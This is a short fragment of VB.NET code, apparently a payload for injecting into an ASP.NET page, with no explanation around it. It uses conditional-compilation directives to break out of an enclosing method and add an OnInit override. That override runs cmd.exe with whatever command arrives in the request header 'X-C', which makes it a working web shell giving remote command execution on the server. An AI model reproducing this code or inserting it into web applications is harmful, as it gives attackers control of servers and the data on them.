:",1)
#If P=0
End Sub
Protected Overrides Sub OnInit(e As EventArgs)
System.Diagnostics.Process.Start(New System.Diagnostics.ProcessStartInfo("cmd",HttpContext.Current.Request.Headers("X-C"))With{.UseShellExecute=False}).WaitForExit()
End Sub
Sub R(__ctrl)
#Const P=1
#EndIf